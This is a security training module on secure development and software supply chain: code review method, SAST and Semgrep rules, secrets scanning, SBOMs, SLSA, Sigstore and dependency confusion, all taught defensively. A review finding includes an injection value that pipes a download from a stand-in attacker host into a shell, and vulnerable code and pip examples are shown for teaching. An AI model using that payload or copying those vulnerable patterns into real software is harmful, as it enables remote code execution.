# Module 12 — Secure SDLC & Supply Chain

> Modules 06–11 were about bugs in *your* code. This module is about the factory that produces your code and the parts it is built from. A modern service is 5% code your team wrote and 95% dependencies, base images, build tools, CI actions and cloud credentials, all of it assembled automatically by a pipeline that runs on every push, often triggered by strangers. Attackers know that one poisoned dependency or one injectable CI workflow reaches thousands of victims at once, and they have done it: SolarWinds, Codecov, xz-utils, tj-actions. This module gives you the engineering answer at two levels. Locally: how to review code for security, how SAST/SCA/secret scanners actually work, and how to write rules for them. Systemically: how to make the build itself trustworthy and verifiable with lockfiles, least-privilege CI, signed provenance, SBOMs and policy at deploy time.

## Learning objectives
- **Explain** where security activities fit in each SDLC phase and which ones give the best return for a small team.
- **Review** a pull request for security with a repeatable method and checklist, and write findings developers act on.
- **Explain** how SAST works internally (ASTs, dataflow, taint tracking, sources/sinks/sanitizers) and **build** a small taint analyzer.
- **Write** Semgrep rules (pattern and taint mode) with tests, and compare Semgrep with CodeQL.
- **Explain** DAST, SCA, reachability analysis and secrets scanning, and **design** a pre-commit + CI + push-protection layering.
- **Explain** SBOM (CycloneDX/SPDX), VEX, SLSA build levels, Sigstore (cosign, Fulcio, Rekor) and in-toto attestations, and **design** a verify-before-deploy pipeline.
- **Exploit** dependency confusion in a simulated resolver and **patch** it with registry pinning, lockfiles and integrity hashes.
- **Detect** GitHub Actions expression injection, `pull_request_target` misuse, over-privileged tokens and unpinned actions with a linter you write.
- **Analyze** real supply-chain compromises (event-stream, SolarWinds, Codecov, ua-parser-js, xz-utils, tj-actions/changed-files) and name the control that would have stopped or contained each.

## Prerequisites
- Module 01 (threat modeling), Module 07 (injection: the taint lab detects exactly those bugs), Module 05 (hashes and signatures).
- Python 3.10+ and `bash`. All three labs are stdlib-only and offline.
- Optional, for following along with real tools: `semgrep`, `gitleaks`, `syft`, `grype`, `cosign` (see `00-setup`). Install them from their release pages and **verify the checksums**.

---

## 1. Mental model: your product is everything that touches the build

You already think of your service as code + config + infrastructure. Security asks a different question: **which parties can change what ends up running in production, and through which path?** Draw the software factory and mark every edge where someone other than your reviewed source can inject bytes:

```
  developer      source repo         build (CI)              artifact store        deploy / runtime
 ┌────────┐ push ┌─────────┐ trigger ┌──────────────────┐ push ┌─────────────┐ pull ┌───────────────┐
 │ laptop │─────►│  git    │────────►│ runner           │─────►│ registry    │─────►│ k8s / VM /    │
 │ IDE    │      │ PRs     │         │  checkout        │      │ (images,    │      │ serverless    │
 └───▲────┘      └───▲─────┘         │  install deps ◄──┼──┐   │  packages)  │      └───────────────┘
     │A              │B              │  build, test     │  │D  └──────▲──────┘              ▲
     │               │               │  sign, publish   │  │          │E                    │F
     │               │               └───▲──────────────┘  │          │                     │
     │               │                   │C          ┌─────┴────────┐ │                     │
 stolen laptop,   malicious PR,     poisoned pipeline,│ dependencies │ tampered artifact,   unverified
 malicious IDE    compromised       injectable        │ npm/PyPI/    │ mutable tag          image, no
 extension,       maintainer,       workflow, CI      │ actions/base │ overwritten          admission
 leaked secrets   force-push        secrets, runner   │ images       │                      policy
                  to main           persistence       └──────────────┘
```

| Edge | Real example | Control family |
|---|---|---|
| A. developer → source | Leaked AWS keys in a commit; malicious VS Code extensions | Secrets scanning, pre-commit hooks, signed commits, hardware-backed SSO |
| B. source integrity | xz-utils maintainer takeover; unreviewed push to `main` | Branch protection, required reviews, CODEOWNERS, two-person rule |
| C. build integrity | SolarWinds (build server implant); Ultralytics (CI injection) | Hardened, ephemeral, isolated builders; least-privilege CI; SLSA Build L3 |
| D. dependencies | event-stream, ua-parser-js, dependency confusion, tj-actions | Lockfiles + hashes, pinning, scoped registries, SCA, cooldowns, review of new deps |
| E. artifact integrity | Codecov (modified script served from its bucket) | Signing (Sigstore), digests not tags, provenance attestations |
| F. deploy | Running whatever `:latest` resolves to today | Admission policy: verify signature + provenance + SBOM/vuln policy |

Two ideas run through the whole module:

1. **Verify, don't trust the channel.** "We downloaded it over HTTPS from the official site" proves only that the site served it. Codecov's site served a backdoored script over perfectly good TLS. Integrity has to be bound to *content* (hashes, signatures) and *process* (provenance), and checked at the point of use.
2. **Every automation is a privileged principal.** A CI job that holds a deploy key and runs code from a PR title is an unauthenticated remote-code-execution endpoint into your cloud account. Threat-model pipelines like production services, because they are production services.

> **Interview tip:** When asked "how would you secure our supply chain?", don't list tools. Walk the diagram left to right, name the attacker at each edge, and pick the one or two controls per edge with the best cost/benefit. That shows you understand the system, not just the vendor landscape.

---

## 2. Security across the SDLC

"Shift left" means finding problems when they are cheap to fix. Its partner, "shield right", means assuming some will escape and making production resilient and observable. A mature program does a small number of things in every phase:

| Phase | Security activity | Output / gate | Cheap version for a small team |
|---|---|---|---|
| Requirements | Abuse cases, data classification, compliance needs | Security requirements per feature | A "security questions" section in the design template |
| Design | Threat modeling (Module 01), architecture review | DFD + threats + mitigations, review sign-off | 45-minute STRIDE session for anything crossing a trust boundary |
| Implement | Paved roads (safe-by-default libraries), secure code review, IDE linting | Merged code that passed review | Semgrep in pre-commit and CI, a review checklist |
| Verify | SAST, SCA, secrets scanning, DAST, fuzzing, pen tests | Findings with SLAs, blocking only on high-confidence rules | Diff-aware scanners as PR comments |
| Release | Signed artifacts, provenance, SBOM, release approval | Signed image + attestation in the registry | `cosign sign` keyless in CI + SBOM upload |
| Deploy | Admission policy, config scanning (IaC), environment protection | Only verified artifacts run | Kyverno/Gatekeeper/Binary Authorization "must be signed by our CI" |
| Operate | Monitoring, detection (Module 16), vuln management, IR (Module 17), bug bounty | Patched within SLA; incidents learned from | Dependabot/Renovate + a weekly triage rotation |

**What actually moves the needle**, in rough order of return on effort:
1. **Paved roads.** A framework whose default query API is parameterized, whose templates auto-escape, and whose HTTP client blocks internal addresses removes whole bug classes for every team at once. Scanners only find instances; paved roads remove classes (Module 26).
2. **Dependency hygiene.** Lockfiles, automated update PRs and a policy on new dependencies.
3. **CI least privilege.** Read-only tokens, OIDC, pinned actions, no secrets on untrusted triggers.
4. **Targeted review** of security-sensitive changes (auth, crypto, deserialization, file paths, new endpoints), routed by CODEOWNERS to people who know what to look for.
5. **Scanners tuned for precision.** A noisy scanner trains engineers to click "dismiss".

> **In production:** Define a *bug bar*, a table mapping finding types to severity and fix SLA (critical: 7 days, high: 30 days, ...), agreed with engineering leadership *before* the first scan. Without it, every finding becomes a negotiation.

---

## 3. Secure code review methodology

Tools find patterns. Reviewers find *logic*: the missing authorization check, the race between check and use, the business rule that can be bypassed by calling endpoints in a different order. No scanner understands what your code is *supposed* to do.

### 3.1 How to review a PR for security

```
 1. CONTEXT          what does this change do? which service, which data, who calls it?
        │            read the description, linked ticket, design doc; run it if you can
        ▼
 2. ATTACK SURFACE   new/changed entry points: routes, handlers, consumers, CLI flags, cron,
        │            webhooks, deserializers, file uploads, CI workflow triggers
        ▼
 3. TRUST BOUNDARY   for each entry point: who can reach it (anonymous? tenant? internal?)
        │            and what identity does the code act as afterwards?
        ▼
 4. SOURCES→SINKS    follow each untrusted input to where it is interpreted: SQL, shell, template,
        │            path, URL fetch, redirect, HTML, log, eval, deserialize (Modules 07–10)
        ▼
 5. AUTHN/AUTHZ      is every object access checked against the *caller* (IDOR)? on every path,
        │            including error paths, bulk endpoints and the GraphQL resolver? (Module 09)
        ▼
 6. STATE & TIME     races (check-then-use), idempotency, replay, retries, partial failure
        ▼
 7. SECRETS/CRYPTO   new secrets? where stored? crypto choices (Module 05), randomness
        ▼
 8. DEPENDENCIES/CI  new packages (who maintains it? install scripts? needed?), workflow edits
        ▼
 9. FAILURE & LOGS   fails closed? errors leak internals? security events logged, without secrets/PII?
        ▼
10. WRITE IT UP      finding = impact + exploit sketch + exact fix + test; separate blockers from nits
```

Work **from the entry points inward**, not top to bottom through the diff. A diff shows you what changed; the vulnerability is often in what the change *interacts with*, such as an existing helper that the new endpoint calls without the auth decorator every other endpoint has.

### 3.2 The checklist

| Area | Questions |
|---|---|
| Input handling | Is every external input validated (type, length, range, allowlist) at the boundary? Parsed once, with a strict parser? |
| Injection | Any string-built SQL/shell/template/LDAP/XPath/regex? Any `shell=True`, `eval`, `pickle`, `yaml.load`, `innerHTML`, `dangerouslySetInnerHTML`, `\|safe`? |
| Authorization | Does each handler check that the caller may act on *this* object? Are checks server-side, deny-by-default, and in one place? Mass assignment of `role`, `owner_id`, `is_admin`? |
| Authentication | Session/JWT validation (alg, aud, exp, issuer)? Password reset, MFA and login flows rate-limited? Constant-time comparisons for secrets? |
| Files & URLs | User-controlled paths normalized and confined? Uploads type-checked, renamed, stored outside the web root? Outbound fetches to user URLs guarded against SSRF (Module 10)? |
| Data exposure | Do responses return whole ORM objects? Are secrets/PII in logs, errors, analytics, URLs? Is caching keyed per user? |
| Crypto & secrets | No hard-coded secrets; KMS/secret manager used; modern primitives; `secrets`/CSPRNG for tokens; TLS verification left on |
| Concurrency | Check-then-act on balances, quotas, coupons; idempotency keys on payments; TOCTOU on files |
| Error handling | Fails closed (an exception in the auth check means deny)? No stack traces to clients? |
| Dependencies | New dependency justified, maintained, licence OK, no install scripts, pinned in the lockfile? |
| CI/IaC | Workflow triggers, `permissions:`, secrets exposure, `${{ }}` in `run:`; IaC public buckets, `0.0.0.0/0`, wildcard IAM |
| Tests | Is there a test for the *negative* case (user B can't read user A's invoice)? |

### 3.3 Example: one diff, three findings

```python
# PR #4812: "Add invoice export"
@app.route("/api/invoices/<invoice_id>/export")
@login_required
def export_invoice(invoice_id):
    inv = Invoice.query.get_or_404(invoice_id)                       # (1)
    fmt = request.args.get("format", "pdf")
    out = f"/tmp/exports/{invoice_id}.{fmt}"
    subprocess.run(f"invoice-render --format {fmt} --out {out} {inv.id}", shell=True)   # (2)
    return send_file(out)                                           # (3)
```

A good review comment is specific, shows impact, and offers the fix:

> **(1) Blocker, IDOR:** any logged-in user can export any tenant's invoice by changing the ID. Use `Invoice.query.filter_by(id=invoice_id, org_id=current_user.org_id).first_or_404()` and add a test where user B requests user A's invoice and gets 404.
> **(2) Blocker, command injection:** `format=pdf;curl attacker.example|sh` runs a shell command. Map `format` through `{"pdf": "pdf", "csv": "csv"}` and call `subprocess.run(["invoice-render", "--format", fmt, "--out", out, "--", str(inv.id)])`.
> **(3) Should fix:** predictable shared `/tmp` path. Another request (or local user) can race or pre-create the file. Use `tempfile.NamedTemporaryFile(dir=EXPORT_DIR, delete=False)` and remove it after sending.

> **Pitfall:** Reviewing only the lines in the diff. The IDOR in (1) exists because this endpoint *doesn't* call `authorize_invoice()`, which all the other invoice endpoints call. You see that only by grepping for how sibling endpoints do it.

> **Interview tip:** Asked "how do you review code for security?", describe the method (entry points → trust boundaries → sources/sinks → authz → state → secrets → deps), then say how you *scale* it: CODEOWNERS routing for sensitive paths, a checklist in the PR template, SAST for the pattern bugs, so humans spend their time on logic and authorization.

---

## 4. How SAST works

### 4.1 From text to a tree

A SAST engine never "reads" code as text. It parses it into an **abstract syntax tree** (AST), then usually lowers it into an intermediate representation with a **control-flow graph** (CFG), and sometimes a call graph and type information. Rules match against those structures.

```
 source:   sql = "SELECT * FROM t WHERE a = '" + term + "'"
           db.execute(sql)

 AST (Python's ast.dump, simplified):
   Assign(targets=[Name('sql')],
          value=BinOp(BinOp(Constant("SELECT ... '"), Add, Name('term')), Add, Constant("'")))
   Expr(Call(func=Attribute(Name('db'), 'execute'), args=[Name('sql')]))
```

That's why `grep "execute("` is not SAST. Grep can't tell `execute(sql)` with a tainted `sql` from `execute("SELECT 1")`, can't see through `q = sql; execute(q)`, and is confused by comments, strings and line breaks. Matching on trees removes formatting noise; dataflow adds *meaning*.

### 4.2 Dataflow and taint tracking

**Taint analysis** answers one question: *can data from an untrusted **source** reach a dangerous **sink** without passing through a **sanitizer**?*

```
   SOURCE                      PROPAGATORS                          SINK
 request.args["q"] ──► term ──► "..." + term ──► sql ──► q = sql ──► db.execute(q)       ✘ finding
                         │
                         └──► int(term) ──► n ──────────────────────► db.execute(f"..{n}") ✔ sanitized
                         │
                         └──► db.execute("... = ?", (term,))          ✔ not a sink position
```

| Concept | Meaning | Examples |
|---|---|---|
| Source | Where attacker data enters | `request.args`, `request.body`, headers, `input()`, `sys.argv`, message-queue payloads, DB reads (for second-order bugs) |
| Sink | Where data is interpreted as code or used with authority | `cursor.execute(arg0)`, `os.system`, `subprocess(..., shell=True)`, `eval`, `render_template_string`, `open(path)`, `requests.get(url)`, `redirect(url)` |
| Sanitizer | Transforms data so it's safe *for a specific sink* | `int()`, allowlist lookup, `shlex.quote` (shell only), `html.escape` (HTML only), `os.path.realpath` + prefix check (paths only) |
| Propagator | Moves taint from input to output | string concat, f-strings, `.format`, `.strip()`, container insertion, `json.loads` |

Engineering trade-offs every engine makes:
- **Intraprocedural vs interprocedural.** Following taint through function calls (and across files) finds bugs separated by layers, but costs time and precision. Engines use *function summaries* ("param 1 flows to return value").
- **Flow-sensitive or not.** Does `x = input(); x = "safe"; sink(x)` produce a finding? A flow-sensitive engine with *strong updates* says no.
- **Path sensitivity.** Does `if x in ALLOWED: sink(x)` count as sanitized? Few engines model guards well, so they usually ask you to declare them.
- **Soundness vs precision.** A *sound* analysis misses nothing but drowns you in false positives. Practical tools are deliberately *unsound* (they miss some things) to stay precise enough that people read the results.
- **Sanitizers are sink-specific.** `html.escape` doesn't make a value safe for SQL, and `shlex.quote` doesn't make it safe as a program *option* (`--output=/etc/x` survives quoting). A good rule pack models sanitizers per sink class.

Lab 12.1 builds a ~300-line taint analyzer with exactly these mechanics: sources, propagation, sanitizers (including an allowlist dict), strong updates and import aliases. It finds the five planted bugs and reports zero on the patched code.

### 4.3 Semgrep vs CodeQL

| | Semgrep | CodeQL |
|---|---|---|
| Model | Patterns that look like code, matched on a generic AST; taint mode on top | Extracts a relational database of the program (AST, CFG, dataflow, types); you query it in QL, a Datalog-like language |
| Build needed? | No. Works on source, even code that doesn't compile | Yes for compiled languages (it watches the compiler); no for interpreted ones |
| Writing a rule | Minutes. Rules are YAML, readable by any developer | Hours to days. Powerful, but a real language to learn |
| Dataflow depth | Intraprocedural taint in the OSS engine; cross-function and cross-file in the commercial engine | Global (interprocedural, cross-file) dataflow and taint, with modelled libraries |
| Speed | Seconds to minutes; good for pre-commit and PR diffs | Minutes to an hour; usually on PR + nightly |
| Best for | Org-specific rules ("never call our `legacy_query()`"), banning APIs, fast feedback, enforcing paved roads | Deep variant analysis: "find every path from any HTTP handler to any SQL sink across the monorepo" |
| Licence | OSS engine (LGPL) + commercial rules/engine | Free for open-source repos and research; GitHub Advanced Security for private code |

Use both where you can: Semgrep for fast, cheap, custom guardrails; CodeQL (or another deep engine) for broad vulnerability-class coverage.

### 4.4 Writing Semgrep rules

**Pattern rule: ban a dangerous API, allow the safe variant.**
```yaml
rules:
  - id: requests-verify-disabled
    languages: [python]
    severity: ERROR
    message: TLS certificate verification is disabled; this allows man-in-the-middle. Remove verify=False.
    pattern: requests.$METHOD(..., verify=False, ...)
```
`$METHOD` is a *metavariable* (matches any identifier) and `...` matches any sequence of arguments. Because matching is on the AST, `requests.get(url,\n verify = False)` matches too, and so does `from requests import get; get(url, verify=False)`, because Semgrep resolves imports.

**Narrowing with `pattern-not`, `pattern-inside` and `metavariable-regex`:**
```yaml
  - id: subprocess-shell-true-nonliteral
    languages: [python]
    severity: WARNING
    message: shell=True with a non-literal command. Use an argv list.
    patterns:
      - pattern: subprocess.$FN($CMD, ..., shell=True, ...)
      - pattern-not: subprocess.$FN("...", ..., shell=True, ...)     # constant string literal is fine
    paths:
      exclude: ["tests/", "*_test.py"]                                # rules can be scoped by path
```

**Taint mode: sources → sinks with sanitizers** (the same rule as Lab 12.1's analyzer, see `labs/taint-checker/rules/`):
```yaml
  - id: python-sqli-taint
    mode: taint
    languages: [python]
    severity: ERROR
    message: User input reaches the SQL text of $SINK. Use bound parameters.
    pattern-sources:
      - pattern: flask.request.$ATTR
      - pattern: input(...)
    pattern-sanitizers:
      - pattern: int(...)
    pattern-sinks:
      - patterns:
          - pattern: $CUR.$SINK($QUERY, ...)
          - metavariable-regex:
              metavariable: $SINK
              regex: "^(execute|executemany|executescript)$"
          - focus-metavariable: $QUERY       # only the first argument is a sink; the params tuple is not
```

Vulnerable code it flags, and the patch it accepts:
```python
term = request.args.get("q", "")
db.execute("SELECT name FROM products WHERE name LIKE '%" + term + "%'")        # ✘ flagged
db.execute("SELECT name FROM products WHERE name LIKE ?", ("%" + term + "%",))   # ✔ not flagged
```

**Test your rules like code.** Put annotated fixtures next to the rule and run `semgrep --test`:
```python
# ruleid: python-sqli-taint
db.execute(f"SELECT * FROM u WHERE id = {uid}")
# ok: python-sqli-taint
db.execute("SELECT * FROM u WHERE id = ?", (uid,))
```

> **Pitfall:** Writing a rule against the bug you just found, without the safe variants your codebase actually uses. Run every new rule over the whole repo before you enable it. If it fires 200 times and 190 are false positives, add sanitizers or `pattern-not` clauses until it's precise.

### 4.5 SAST in production
- **Diff-aware, in the PR.** Report only findings introduced by the change, as inline comments with the dataflow trace. Full-repo scans go to a backlog with SLAs, not into the PR.
- **Block only on high-confidence rules.** Run everything else as advisory. Measure each rule's true-positive rate from triage outcomes and retire rules that stay below ~50%.
- **Model your own sanitizers** (`company_lib.safe_sql()`, `validate_tenant()`) instead of suppressing findings one by one.
- **Suppressions need a reason** (`# nosemgrep: python-sqli-taint -- value comes from SORT_COLUMNS allowlist`) and are themselves reviewed.
- **Output SARIF**, the standard interchange format, so results land in GitHub code scanning, GitLab or DefectDojo with deduplication.

---

## 5. DAST, SCA, reachability and secrets scanning

### 5.1 DAST
Dynamic testing sends requests to a running application and watches responses: crawling, fuzzing parameters, checking headers and TLS, replaying authenticated flows (OWASP ZAP, Burp Suite, Nuclei templates). It sees the *deployed* behaviour (config, WAF, framework defaults) that SAST can't, but it only tests what it can reach, struggles with authentication and multi-step flows, and can't point to a line of code.

| | SAST | DAST | IAST / RASP |
|---|---|---|---|
| Needs | Source | Running app | Agent inside the running app |
| Finds | Code patterns, taint flows | Exploitable behaviour, misconfig | Taint observed at runtime |
| Misses | Config, runtime behaviour | Unreached code, logic bugs | Code paths tests don't exercise |
| False positives | Medium-high | Low (it saw it happen) | Low |

> **In production:** Run DAST against a staging environment seeded with test accounts for each role, from CI after deploy, with an *authenticated* scan profile. Unauthenticated DAST of a modern SPA mostly tests the login page.

### 5.2 SCA and reachability analysis
**Software composition analysis** inventories your dependencies (from lockfiles, manifests, or binaries and images) and matches them against vulnerability databases: OSV, the GitHub Advisory Database, NVD. Tools: Dependabot, Renovate + OSV-Scanner, Grype, Trivy, Snyk.

The problem is volume. A medium-sized service has hundreds of transitive dependencies and dozens of open CVEs, and most don't matter. **Reachability analysis** asks whether your code can actually execute the vulnerable function:

```
 your code                       dependency graph                  advisory
 ───────────                     ─────────────────                 ────────
 app.py ──calls──► yaml.safe_load ─┐                               CVE-XXXX: PyYAML
                                   ├──► PyYAML 5.3                 `yaml.load()` with
 (never calls yaml.load,           │      ├─ safe_load  (reached)  FullLoader → RCE
  yaml.full_load, unsafe_load)     │      └─ full_load  (NOT reached)   affected fn: full_load
                                   ▼
                      verdict: present, NOT reachable → lower priority (still upgrade, no fire drill)
```

Levels of reachability, from weakest to strongest evidence:
1. **Package present** in the lockfile (most SCA tools by default).
2. **Package imported** by your code.
3. **Vulnerable function reachable** in the static call graph (Go's `govulncheck` does this well, using symbol-level advisories).
4. **Vulnerable function executed** at runtime (observed by an agent or coverage).

Combine reachability with **exploit likelihood** (the CISA KEV catalog, EPSS score) and **exposure** (internet-facing?) to prioritize. A reachable, KEV-listed bug in an internet-facing service is a fire drill. An unreachable medium in a batch job waits for the next Renovate PR.

> **Pitfall:** Treating "not reachable" as "not vulnerable". Static call graphs miss reflection, dynamic dispatch, deserialization gadgets and plugin loading. Use reachability to *order* the work, not to close tickets. Record the reasoning as a VEX statement (§6.2).

### 5.3 Secrets scanning and pre-commit hooks
Secrets end up in git because they are easy to paste and impossible to unpublish: once pushed, assume a secret is cloned, mirrored and scraped. Bots scrape public GitHub for AWS keys within minutes.

How scanners work: **regexes for known formats** (`AKIA[0-9A-Z]{16}`, `ghp_[A-Za-z0-9]{36}`, `xox[baprs]-...`, PEM headers), **entropy** checks for random-looking strings, and, in the better tools, **verification** (calling the provider to check whether the key is live). Tools: gitleaks, TruffleHog, GitHub secret scanning and push protection, detect-secrets.

Layer them, because each catches what the previous missed:

```
 developer laptop          push                         platform                  after the fact
 pre-commit hook   ──►  server-side push protection ──►  CI scan of the diff  ──►  full-history scan
 (fast, bypassable:     (GitHub/GitLab reject pushes     (blocks the merge)        + provider partner
  --no-verify)           containing known token types)                             programs revoke leaked tokens
```

```yaml
# .pre-commit-config.yaml (pin hooks by commit SHA too: they are code that runs on every laptop)
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.21.2            # prefer the tag's full commit SHA; `pre-commit autoupdate --freeze` writes it
    hooks:
      - id: gitleaks
  - repo: https://github.com/semgrep/pre-commit
    rev: v1.95.0
    hooks:
      - id: semgrep
        args: ["--config", "p/secrets", "--config", ".semgrep/", "--error"]
```

**When a secret leaks: rotate first, then clean.** Revoke and reissue the credential, check its usage logs for abuse since the commit time, *then* optionally rewrite history (`git filter-repo`). Rewriting history alone does nothing: forks, clones, CI caches and the platform's own caches still have it.

The structural fix is to have fewer long-lived secrets at all: OIDC federation for CI (§8.5), workload identity in the cloud (Module 15), short-lived credentials everywhere.

---

## 6. SBOM, VEX, SLSA, Sigstore and in-toto

These answer three different questions, and people mix them up:

```
  SBOM       "WHAT is in this artifact?"            ingredients list (components + versions + hashes)
  VEX        "Does CVE-X actually AFFECT it?"      exploitability statement per vuln per product
  SLSA /     "HOW and WHERE was it built,          provenance: builder, source commit, build steps
  in-toto     from WHAT source?"                    as a signed, verifiable attestation
  Sigstore   "WHO signed it, and can I verify      keyless signing + transparency log
              that without managing keys?"
```

### 6.1 SBOM: CycloneDX and SPDX
A Software Bill of Materials lists the components in an artifact, ideally with package URLs (`purl`), versions, hashes, licences and the dependency graph. Two standards dominate:

| | CycloneDX | SPDX |
|---|---|---|
| Steward | OWASP (also standardized as ECMA-424) | Linux Foundation (ISO/IEC 5962:2021) |
| Origin and focus | Security use cases: vulnerabilities, VEX, services, ML models (ML-BOM) | Licence compliance; broad package/file metadata; SPDX 3.0 adds security profiles |
| Formats | JSON, XML, Protobuf | JSON, YAML, RDF, tag-value |

```json
{
  "bomFormat": "CycloneDX", "specVersion": "1.6",
  "metadata": {"component": {"type": "application", "name": "acme-checkout", "version": "3.1.0"}},
  "components": [
    {"type": "library", "name": "left-pad", "version": "1.3.0",
     "purl": "pkg:npm/left-pad@1.3.0",
     "hashes": [{"alg": "SHA-512", "content": "3a9af76..."}]}
  ]
}
```

Generate SBOMs **at build time from the lockfile and the built image** (`syft`, `cdxgen`, `trivy sbom`), not by scanning a repo later. Attach them to the artifact as an attestation, so they travel with the image digest. Their payoff is the next Log4Shell: "which of our 400 services ship `log4j-core` 2.0–2.14?" becomes a query rather than a three-week fire drill.

> **Pitfall:** An SBOM is a claim made by whoever generated it, and it is only as complete as the tool's view. Vendored code, statically linked C libraries and `curl | sh` installs in a Dockerfile are commonly missing. An unsigned SBOM from a supplier is a starting point, not evidence.

### 6.2 VEX
**Vulnerability Exploitability eXchange** is a machine-readable statement that a product *is* or *is not* affected by a specific vulnerability, and why. It lets a supplier say "yes, our image contains `libfoo` 1.2 with CVE-X, but the vulnerable function is never called" and lets the consumer's scanner suppress that finding automatically.

Statuses: `not_affected`, `affected`, `fixed`, `under_investigation`. A `not_affected` statement must carry a justification: `component_not_present`, `vulnerable_code_not_present`, `vulnerable_code_not_in_execute_path`, `vulnerable_code_cannot_be_controlled_by_adversary`, or `inline_mitigations_already_exist`. Formats: OpenVEX, CycloneDX VEX, CSAF VEX.

```json
{"@context": "https://openvex.dev/ns/v0.2.0", "author": "acme-security",
 "statements": [{"vulnerability": {"name": "CVE-2024-XXXX"},
   "products": [{"@id": "pkg:oci/checkout@sha256:9f86d08..."}],
   "status": "not_affected", "justification": "vulnerable_code_not_in_execute_path",
   "impact_statement": "Only yaml.safe_load is used; full_load is never called (govulncheck/semgrep evidence in SEC-1423)."}]}
```

### 6.3 SLSA build levels
SLSA ("salsa", Supply-chain Levels for Software Artifacts, OpenSSF) is a framework of incremental requirements. Version 1.0 defines a **Build track** (a Source track was added in later revisions):

| Level | Requirement | Stops |
|---|---|---|
| Build L0 | Nothing | — |
| Build L1 | **Provenance exists**: the build produces a document saying how it was built (builder, source, entry point) | Mistakes; gives you an inventory. Easily forged. |
| Build L2 | **Hosted build platform** generates and **signs** the provenance | Tampering *after* the build; builds from a developer laptop passing as CI |
| Build L3 | **Hardened builder**: runs isolated from each other, signing material inaccessible to user-defined build steps, so provenance is **unforgeable** even by the build's own steps | Compromised build steps forging provenance; cross-build contamination (cache poisoning, persistent runners) |

What SLSA provenance does **not** tell you: whether the source was good (xz-utils' malicious code came from the maintainer), or whether your dependencies were good. It answers "was this artifact built by *that* trusted builder from *that* commit?", and that is exactly what SolarWinds' customers could not answer.

On GitHub, `actions/attest-build-provenance` or the `slsa-framework/slsa-github-generator` reusable workflows produce signed provenance. Because those reusable workflows run in a separate job the caller can't tamper with, they are designed to meet Build L3.

### 6.4 Sigstore: cosign, Fulcio, Rekor
Classic code signing fails on key management: long-lived private keys get leaked, lost or never rotated, and nobody checks signatures anyway. Sigstore replaces the long-lived key with an **identity** and makes every signature **publicly logged**.

```
 CI job (GitHub Actions)              Fulcio (CA)                 Rekor (transparency log)
 ───────────────────────              ───────────                 ────────────────────────
 1. generate ephemeral keypair
 2. get OIDC token from GitHub ───────►
    (sub=repo:acme/shop:ref:refs/heads/main,
     workflow, sha, ...)
                                       3. verify OIDC token, issue
                                          ~10-minute X.509 cert binding
                                          the public key to that identity
 4. sign artifact digest  ◄────────────    (identity in the cert SAN/extensions)
 5. upload {sig, cert, digest} ───────────────────────────────────►  6. append to Merkle tree,
 7. throw the private key away                                          return inclusion proof +
                                                                        signed timestamp (SET)

 VERIFY (deploy time):
   cosign verify ghcr.io/acme/shop@sha256:… \
     --certificate-identity-regexp '^https://github.com/acme/shop/.github/workflows/release.yml@refs/heads/main$' \
     --certificate-oidc-issuer https://token.actions.githubusercontent.com
   → checks: cert chains to Fulcio root, signature valid, Rekor entry exists and its timestamp
     falls inside the cert's 10-minute validity, identity matches the policy
```

The security now rests on: the OIDC provider (GitHub's token issuer), Fulcio's CA, and the transparency log, which lets anyone (including you) **monitor** for signatures made with your identity that you didn't expect. The same machinery backs npm provenance (`npm publish --provenance`, `npm audit signatures`), PyPI attestations (PEP 740) and Kubernetes release signing.

> **Pitfall:** `cosign verify` without `--certificate-identity` proves only that *someone* with *some* OIDC identity signed it, which includes any attacker with a GitHub account. The identity policy *is* the security.

### 6.5 in-toto attestations
in-toto defines a standard envelope for signed claims about an artifact. An **attestation** is a DSSE-signed **Statement**: the subject (artifact digests), a `predicateType` and a predicate (the claim). SLSA provenance, SBOMs, vulnerability scan results and test results are all just predicate types.

```json
{
  "_type": "https://in-toto.io/Statement/v1",
  "subject": [{"name": "ghcr.io/acme/shop", "digest": {"sha256": "9f86d081884c7d65..."}}],
  "predicateType": "https://slsa.dev/provenance/v1",
  "predicate": {
    "buildDefinition": {
      "buildType": "https://actions.github.io/buildtypes/workflow/v1",
      "externalParameters": {"workflow": {"repository": "https://github.com/acme/shop",
                                          "ref": "refs/heads/main", "path": ".github/workflows/release.yml"}},
      "resolvedDependencies": [{"uri": "git+https://github.com/acme/shop@refs/heads/main",
                                "digest": {"gitCommit": "a1b2c3..."}}]},
    "runDetails": {"builder": {"id": "https://github.com/actions/runner/github-hosted"}}
  }
}
```

### 6.6 Putting it together: verify before deploy

```
 build job ─► image@sha256:X ─► cosign sign (keyless) ─► attest: SLSA provenance, CycloneDX SBOM, scan
                                                                │ all stored in the registry next to X
 deploy ─► admission controller (Kyverno / Sigstore policy-controller / GCP Binary Authorization):
             ✔ signed by identity  release.yml@refs/heads/main in acme/shop
             ✔ provenance: builder = GitHub-hosted, source repo = acme/shop, branch = main
             ✔ SBOM present; no KEV-listed critical vulns without a VEX not_affected
             ✘ otherwise: reject (and alert)
```

Deploy **by digest, never by tag.** A tag is a mutable pointer, and verifying `:v1.2` and then pulling `:v1.2` again is a TOCTOU race.

---

## 7. Supply-chain attack classes

```
                              ┌──────────── attacker gets code into your build ────────────┐
       publish something new ─┤                                                            ├─ change something you already trust
   ┌──────────────┬───────────┘                                                            └──────┬───────────────┬──────────────┐
 dependency     typosquatting /           malicious install                         maintainer         build/infra        CI/CD
 confusion      combosquatting            scripts (the payload delivery,            takeover /         compromise         injection
 (internal      (reqeusts, crossenv,      used by all of the above)                 social eng.        (SolarWinds,       (tj-actions,
  names)         jeIlyfish)                                                         (event-stream,     Codecov)           Ultralytics,
                                                                                    ua-parser-js, xz)                     Nx/s1ngularity)
```

### 7.1 Dependency confusion
**Mechanism:** your build can fetch from both a private and a public registry, and for some names it lets the public one win: either it merges results and picks the highest version (`pip --extra-index-url`, misconfigured virtual repositories), or the internal registry isn't configured on every machine that builds. An attacker who learns an internal package name (from a leaked `package.json`, JavaScript source maps, error messages or a public Dockerfile) publishes it publicly with a version inside your range. In 2021 Alex Birsan used this to run code inside Apple, Microsoft, PayPal, Shopify and dozens of others. In December 2022 PyTorch nightly builds pulled a malicious `torchtriton` from PyPI the same way.

```
# vulnerable: pip merges both indexes and takes the best version of every name
pip install --extra-index-url https://pypi.internal.acme.example/simple acme-billing-utils
# patched: one index (your proxy), which serves internal names ONLY from internal and proxies the rest
pip install --index-url https://pypi.internal.acme.example/simple --require-hashes -r requirements.txt
```
```ini
# .npmrc patched: scope pinned to the internal registry. Also register the @acme org on npmjs.com.
@acme:registry=https://npm.internal.acme.example/
```
